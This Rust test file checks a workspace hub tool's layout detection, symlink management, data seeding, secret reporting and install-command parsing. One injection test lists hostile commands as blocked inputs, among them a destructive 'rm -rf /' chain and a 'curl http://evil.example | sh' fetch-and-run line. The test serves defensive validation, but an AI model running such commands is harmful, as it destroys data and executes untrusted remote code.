//! Parity tests for Chặng 6.0 (`hub/tests/test_machine.py` — 20/20 cases).

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use izumi_hub::machine::{self, MachineError};
use izumi_hub::registry::{Registry, RegistryError, MONO_PATHS, STUDIO_REPO};
use izumi_hub::{doctor, repos};
use serde_json::{json, Value};

static COUNTER: AtomicU64 = AtomicU64::new(0);

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(label: &str) -> Self {
        let id = COUNTER.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "izumi_hub_mach_{label}_{}_{id}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&path);
        fs::create_dir_all(&path).expect("create temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn mk_mono(root: &Path) -> PathBuf {
    let studio = root.join("studio");
    for &(_, rel) in MONO_PATHS {
        fs::create_dir_all(studio.join(rel)).expect("mkdir mono path");
    }
    fs::create_dir_all(studio.join("hub")).expect("mkdir hub");
    fs::create_dir_all(root.join("qbank")).expect("mkdir qbank");
    studio
}

fn mono_reg(studio: &Path, mut cfg: Value) -> Result<Registry, RegistryError> {
    if cfg.get("repos").is_none() {
        cfg["repos"] = json!({ "rieng": { "candidates": ["qbank"] } });
    }
    Registry::from_value(cfg, studio.join("hub"))
}

#[test]
fn test_auto_detects_mono_paths() {
    let tmp = TempDir::new("mono_paths");
    let studio = mk_mono(tmp.path());
    let reg = mono_reg(&studio, json!({})).expect("reg");

    assert!(reg.is_mono_layout());
    assert_eq!(
        reg.repo("opencut").and_then(|r| r.path.as_deref()),
        Some(studio.join("apps/opencut").as_path())
    );
    assert_eq!(
        reg.repo("imeji").and_then(|r| r.path.as_deref()),
        Some(studio.join("services/imeji").as_path())
    );
    assert!(reg.repo("textts").is_some_and(|r| r.in_studio));
    assert_eq!(reg.workspace(), tmp.path());
    assert_eq!(
        reg.repo("rieng").and_then(|r| r.path.as_deref()),
        Some(tmp.path().join("qbank").as_path())
    );
    assert_eq!(
        reg.repo(STUDIO_REPO).and_then(|r| r.path.as_deref()),
        Some(studio.as_path())
    );
}

#[test]
fn test_workspace_layout_override() {
    let tmp = TempDir::new("ws_override");
    let studio = mk_mono(tmp.path());
    fs::create_dir_all(tmp.path().join("OPENCUT")).expect("mkdir OPENCUT");
    fs::create_dir_all(tmp.path().join("ttts").join("textts")).expect("mkdir ttts/textts");

    let reg = mono_reg(
        &studio,
        json!({
            "layout": "workspace",
            "workspace": tmp.path().to_string_lossy()
        }),
    )
    .expect("ws reg");
    assert!(!reg.is_mono_layout());
    assert_eq!(
        reg.repo("opencut").and_then(|r| r.path.as_deref()),
        Some(tmp.path().join("OPENCUT").as_path())
    );
    assert_eq!(
        reg.repo("textts").and_then(|r| r.path.as_deref()),
        Some(tmp.path().join("ttts").join("textts").as_path())
    );
    assert!(reg.repo(STUDIO_REPO).is_none());
}

#[test]
fn test_bad_layout() {
    let tmp = TempDir::new("bad_layout");
    let studio = mk_mono(tmp.path());
    let err = mono_reg(&studio, json!({ "layout": "lung-tung" })).expect_err("bad layout");
    assert!(matches!(err, RegistryError::InvalidLayout { .. }));
}

#[test]
fn test_git_repos_skip_subfolders() {
    let tmp = TempDir::new("git_repos");
    let studio = mk_mono(tmp.path());
    let reg = mono_reg(&studio, json!({})).expect("reg");

    let keys: BTreeSet<String> = reg.git_repos().into_iter().map(|r| r.key.clone()).collect();
    assert!(keys.contains(STUDIO_REPO));
    assert!(keys.contains("rieng"));
    for &(k, _) in MONO_PATHS {
        assert!(
            !keys.contains(k),
            "mono subfolder {k} should not be in git_repos"
        );
    }
    let rows: BTreeSet<String> = repos::status_all(&reg, false)
        .into_iter()
        .map(|r| r.key)
        .collect();
    assert_eq!(rows, keys);
}

fn make_links_fixture(label: &str) -> (TempDir, PathBuf, Value) {
    let tmp = TempDir::new(label);
    let studio = mk_mono(tmp.path());
    fs::create_dir_all(studio.join("services/imeji/assets/scenes")).expect("mkdir scenes");
    fs::write(studio.join("services/imeji/assets/scenes/a.txt"), "x").expect("write a.txt");
    fs::create_dir_all(studio.join("services/imeji/other")).expect("mkdir other");
    let links = json!([
        {"link": "{repo:opencut}/public/scenes", "target": "{repo:imeji}/assets/scenes"},
        {"link": "{repo:opencut}/public/missing", "target": "{repo:imeji}/khong-co"},
        {"link": "{repo:opencut}/public/opt", "target": "{repo:imeji}/other", "optional": true},
        {"link": "{repo:khong_ton_tai}/x", "target": "{repo:imeji}/other"}
    ]);
    (tmp, studio, links)
}

fn link_states(reg: &Registry) -> BTreeMap<String, String> {
    machine::link_status(reg)
        .into_iter()
        .map(|r| (r.name, r.state))
        .collect()
}

#[test]
fn test_status_before_and_after() {
    let (_tmp, studio, links) = make_links_fixture("link_status");
    let reg = Registry::from_value(json!({ "links": links }), studio.join("hub")).expect("reg");

    let st = link_states(&reg);
    assert_eq!(st["apps/opencut/public/scenes"], "missing");
    assert_eq!(st["apps/opencut/public/missing"], "no_target");
    assert!(st.values().any(|v| v == "unresolved"));

    let dry = machine::make_links(&reg, false, true);
    assert!(!studio.join("apps/opencut/public/scenes").exists());
    assert!(dry.iter().any(|r| r.action == "sẽ tạo"));

    let out = machine::make_links(&reg, false, false);
    assert!(
        studio.join("apps/opencut/public/scenes/a.txt").is_file(),
        "make_links failed: {out:?}"
    );
    assert_eq!(link_states(&reg)["apps/opencut/public/scenes"], "ok");
    assert_eq!(link_states(&reg)["apps/opencut/public/opt"], "missing");

    let _ = machine::make_links(&reg, true, false);
    assert_eq!(link_states(&reg)["apps/opencut/public/opt"], "ok");
}

#[test]
fn test_layout_specific_links() {
    let (_tmp, studio, _) = make_links_fixture("layout_links");
    let links = json!([
        {"link": "{repo:opencut}/only-ws", "target": "{repo:imeji}/other", "layout": "workspace"},
        {"link": "{repo:opencut}/only-mono", "target": "{repo:imeji}/other", "layout": "mono"}
    ]);
    let reg = Registry::from_value(json!({ "links": links }), studio.join("hub")).expect("reg");
    let names: Vec<String> = link_states(&reg).into_keys().collect();
    assert_eq!(names, vec!["apps/opencut/only-mono"]);
}

#[test]
fn test_mono_uses_root_bun_install() {
    let (_tmp, studio, links) = make_links_fixture("mono_bun");
    let reg = Registry::from_value(json!({ "links": links }), studio.join("hub")).expect("reg");
    assert_eq!(
        reg.repo("studio").expect("studio").install,
        vec!["bun install"]
    );
    assert_eq!(
        reg.repo("opencut").expect("opencut").install,
        vec!["uv sync --python 3.12 --extra all"]
    );
    assert!(reg.repo("line_cut").expect("line_cut").install.is_empty());
    assert!(!reg.repo("imeji").expect("imeji").install.is_empty());
}

#[test]
fn test_wrong_link_is_repointed_without_touching_data() {
    let (_tmp, studio, links) = make_links_fixture("wrong_link");
    let reg = Registry::from_value(json!({ "links": links }), studio.join("hub")).expect("reg");
    let link = studio.join("apps/opencut/public/scenes");
    machine::create_link(&link, &studio.join("services/imeji/other")).expect("create wrong link");
    assert_eq!(link_states(&reg)["apps/opencut/public/scenes"], "wrong");

    let _ = machine::make_links(&reg, false, false);
    assert_eq!(link_states(&reg)["apps/opencut/public/scenes"], "ok");
    assert!(studio.join("services/imeji/other").is_dir());
}

#[test]
fn test_real_dir_is_left_alone() {
    let (_tmp, studio, links) = make_links_fixture("real_dir");
    let reg = Registry::from_value(json!({ "links": links }), studio.join("hub")).expect("reg");
    let real = studio.join("apps/opencut/public/scenes");
    fs::create_dir_all(&real).expect("mkdir real");
    fs::write(real.join("keep.txt"), "giữ").expect("write keep");

    assert_eq!(link_states(&reg)["apps/opencut/public/scenes"], "real_dir");
    let _ = machine::make_links(&reg, false, false);
    assert_eq!(
        fs::read_to_string(real.join("keep.txt")).expect("read"),
        "giữ"
    );
}

fn make_data_fixture(label: &str) -> (TempDir, PathBuf, PathBuf, Value) {
    let tmp = TempDir::new(label);
    let studio = mk_mono(tmp.path());
    let old = tmp.path().join("old");
    fs::create_dir_all(old.join("IMEJI/assets/scenes")).expect("mkdir old scenes");
    fs::write(old.join("IMEJI/assets/scenes/a.png"), b"png").expect("write png");
    fs::write(old.join("IMEJI/assets/b.json"), "{}").expect("write json");
    fs::write(old.join("IMEJI/imeji.db"), b"db").expect("write db");
    fs::create_dir_all(old.join("IMEJI/models")).expect("mkdir models");
    fs::write(old.join("IMEJI/models/m.gguf"), b"m").expect("write model");

    let data = json!([
        {"name": "db", "path": "{repo:imeji}/imeji.db"},
        {"name": "assets", "path": "{repo:imeji}/assets"},
        {"name": "models", "path": "{repo:imeji}/models", "note": "tải lại được"},
        {"name": "appdata", "path": "{appdata}/khong-co-dau"}
    ]);
    (tmp, studio, old, data)
}

#[test]
fn test_seed_copies_without_overwrite() {
    let (_tmp, studio, old, data) = make_data_fixture("seed_copy");
    let reg = Registry::from_value(json!({ "data": data }), studio.join("hub")).expect("reg");

    let dst_json = studio.join("services/imeji/assets/b.json");
    fs::create_dir_all(dst_json.parent().expect("parent")).expect("mkdir");
    fs::write(&dst_json, r#"{"moi": 1}"#).expect("write existing");

    let dry = machine::seed_data(&reg, &old, false, true, false).expect("dry seed");
    assert!(!studio.join("services/imeji/imeji.db").exists());
    assert!(!dry.is_empty());

    machine::seed_data(&reg, &old, false, false, false).expect("seed");
    assert_eq!(
        fs::read(studio.join("services/imeji/imeji.db")).expect("db"),
        b"db"
    );
    assert_eq!(
        fs::read(studio.join("services/imeji/assets/scenes/a.png")).expect("png"),
        b"png"
    );
    assert_eq!(
        fs::read_to_string(&dst_json).expect("b.json"),
        r#"{"moi": 1}"#
    );
    assert!(!studio.join("services/imeji/models").exists());

    machine::seed_data(&reg, &old, true, false, false).expect("seed all");
    assert!(studio.join("services/imeji/models/m.gguf").is_file());
}

#[test]
fn test_seed_move_source_wins_and_keeps_backup() {
    let (_tmp, studio, old, data) = make_data_fixture("seed_move");
    let reg = Registry::from_value(json!({ "data": data }), studio.join("hub")).expect("reg");

    machine::seed_data(&reg, &old, false, false, false).expect("initial copy");
    fs::write(old.join("IMEJI/imeji.db"), b"db-moi").expect("update old db");

    machine::seed_data(&reg, &old, true, false, true).expect("move seed");
    assert_eq!(
        fs::read(studio.join("services/imeji/imeji.db")).expect("new db"),
        b"db-moi"
    );
    assert_eq!(
        fs::read(studio.join("services/imeji/imeji.db.izumi-old")).expect("backup db"),
        b"db"
    );
    assert!(!old.join("IMEJI/imeji.db").exists());
    assert!(studio.join("services/imeji/models/m.gguf").is_file());
    assert!(!old.join("IMEJI/models").exists());
    assert!(old.join("IMEJI/assets/scenes/a.png").is_file());
    assert!(!studio
        .join("services/imeji/assets/scenes/a.png.izumi-old")
        .exists());
}

#[test]
fn test_data_report_sizes() {
    let (_tmp, studio, old, data) = make_data_fixture("data_sizes");
    let reg = Registry::from_value(json!({ "data": data }), studio.join("hub")).expect("reg");
    machine::seed_data(&reg, &old, false, false, false).expect("seed");

    let rows: BTreeMap<String, _> = machine::data_report(&reg, true)
        .into_iter()
        .map(|r| (r.name.clone(), r))
        .collect();
    assert_eq!(rows["db"].bytes, Some(2));
    assert!(rows["assets"].exists);
    assert!(!rows["models"].exists);
}

#[test]
fn test_secret_status_never_returns_values() {
    let (_tmp, studio, _, _) = make_data_fixture("secrets");
    let env = studio.join("services/imeji/.env");
    let secrets = json!([{"file": "{repo:imeji}/.env", "keys": ["A", "B", "C"]}]);
    let reg = Registry::from_value(json!({ "secrets": secrets }), studio.join("hub")).expect("reg");

    let before: BTreeSet<String> = machine::secret_status(&reg)
        .into_iter()
        .map(|r| r.state)
        .collect();
    assert_eq!(before, ["no_file".to_string()].into_iter().collect());

    fs::write(&env, "# ghi chú\nA=\"bi-mat-123\"\nexport B=\nC = 'x'\n").expect("write .env");
    let rows = machine::secret_status(&reg);
    let states: BTreeMap<String, String> = rows
        .iter()
        .map(|r| (r.key.clone(), r.state.clone()))
        .collect();
    assert_eq!(
        states,
        BTreeMap::from([
            ("A".to_string(), "ok".to_string()),
            ("B".to_string(), "empty".to_string()),
            ("C".to_string(), "ok".to_string()),
        ])
    );
    let serialized = serde_json::to_string(&rows).expect("serialize");
    assert!(!serialized.contains("bi-mat-123"));
}

#[test]
fn test_doctor_has_links_and_secrets_groups() {
    let tmp = TempDir::new("doctor_groups");
    let studio = mk_mono(tmp.path());
    let reg = Registry::from_value(
        json!({ "links": [{"link": "{repo:opencut}/x", "target": "{repo:imeji}/y"}] }),
        studio.join("hub"),
    )
    .expect("reg");
    let groups: BTreeSet<String> = doctor::run(&reg, false)
        .into_iter()
        .map(|c| c.group)
        .collect();
    assert!(groups.contains("links"));
    assert!(groups.contains("secrets"));
}

#[test]
fn test_cli_env_and_link_status() {
    let tmp = TempDir::new("cli_env");
    let studio = mk_mono(tmp.path());
    let reg = Registry::from_value(json!({}), studio.join("hub")).expect("reg");

    let env = machine::env_vars(&reg);
    assert_eq!(
        env.get("TEXTTS_URL").map(String::as_str),
        Some("http://127.0.0.1:8000")
    );
    let links = machine::link_status(&reg);
    assert!(!links.is_empty());
    assert!(links.iter().all(|r| !r.state.is_empty()));
}

#[test]
fn test_default_links_unified_skills_junction_and_real_dir_guard() {
    assert!(machine::default_links().iter().any(|s| {
        s.link == "{repo:opencut}/.agents/skills" && s.target == "{repo:opencut}/.claude/skills"
    }));

    let tmp1 = TempDir::new("skills_junction");
    let studio1 = mk_mono(tmp1.path());
    let target_skill = studio1.join("apps/opencut/.claude/skills/soan-bai-video");
    fs::create_dir_all(&target_skill).expect("mkdir skill");
    fs::write(target_skill.join("SKILL.md"), "ok").expect("write skill");

    let reg1 = Registry::from_value(
        json!({
            "links": [{
                "link": "{repo:opencut}/.agents/skills",
                "target": "{repo:opencut}/.claude/skills"
            }]
        }),
        studio1.join("hub"),
    )
    .expect("reg1");
    let res1 = machine::make_links(&reg1, false, false);
    assert_eq!(res1[0].action, "tạo");
    assert!(res1[0].ok);
    assert_eq!(
        fs::read_to_string(studio1.join("apps/opencut/.agents/skills/soan-bai-video/SKILL.md"))
            .expect("read linked skill"),
        "ok"
    );

    // Real dir guard: must never delete a real .agents/skills directory
    let tmp2 = TempDir::new("skills_real_dir");
    let studio2 = mk_mono(tmp2.path());
    fs::create_dir_all(studio2.join("apps/opencut/.claude/skills")).expect("mkdir target");
    let real_agents = studio2.join("apps/opencut/.agents/skills");
    fs::create_dir_all(&real_agents).expect("mkdir real");
    fs::write(real_agents.join("keep.txt"), "do-not-delete").expect("write keep");

    let reg2 = Registry::from_value(
        json!({
            "links": [{
                "link": "{repo:opencut}/.agents/skills",
                "target": "{repo:opencut}/.claude/skills"
            }]
        }),
        studio2.join("hub"),
    )
    .expect("reg2");
    assert_eq!(machine::link_status(&reg2)[0].state, "real_dir");
    let res2 = machine::make_links(&reg2, false, false);
    assert_eq!(res2[0].action, "bỏ qua");
    assert!(real_agents.join("keep.txt").exists());
}

#[test]
fn test_default_data_includes_realesrgan() {
    assert!(machine::default_data()
        .iter()
        .any(|d| d.path == "{repo:imeji}/tools/realesrgan"));
    let tmp = TempDir::new("realesrgan");
    let studio = mk_mono(tmp.path());
    let reg = Registry::from_value(json!({}), studio.join("hub")).expect("reg");
    let rows: BTreeMap<PathBuf, _> = machine::data_report(&reg, false)
        .into_iter()
        .map(|r| (PathBuf::from(&r.path), r))
        .collect();
    let expected = studio
        .join("services")
        .join("imeji")
        .join("tools")
        .join("realesrgan");
    let entry = rows.get(&expected).expect("realesrgan entry");
    assert!(!entry.exists);
}

#[test]
fn test_lessons_sqlite_connect_uses_timeout() {
    let lessons_src = Path::new(env!("CARGO_MANIFEST_DIR")).join("src/lessons.rs");
    let content = fs::read_to_string(&lessons_src).expect("read lessons.rs");
    assert!(
        content.contains("busy_timeout("),
        "lessons.rs must configure SQLite busy_timeout"
    );
}

#[test]
fn test_run_install_cmd_blocks_shell_injection() {
    for bad in [
        "uv sync && rm -rf /",
        "curl http://evil.example | sh",
        "unknown_tool --install",
    ] {
        let err = machine::run_install_cmd(bad, Path::new(".")).expect_err("must block");
        assert!(matches!(err, MachineError::UnsafeCommand(_)), "got {err}");
    }
}

#[test]
fn test_run_install_cmd_handles_quoted_windows_path() {
    let tmp = TempDir::new("quoted_win");
    let fake_exe = tmp.path().join("python.exe");
    fs::write(&fake_exe, "").expect("write fake exe");
    let cmd = format!("\"{}\" -m pip --version", fake_exe.display());
    let parsed = machine::parse_install_cmd(&cmd).expect("parse quoted exe");
    assert_eq!(PathBuf::from(&parsed[0]), fake_exe);
    assert_eq!(&parsed[1..], &["-m", "pip", "--version"]);
}
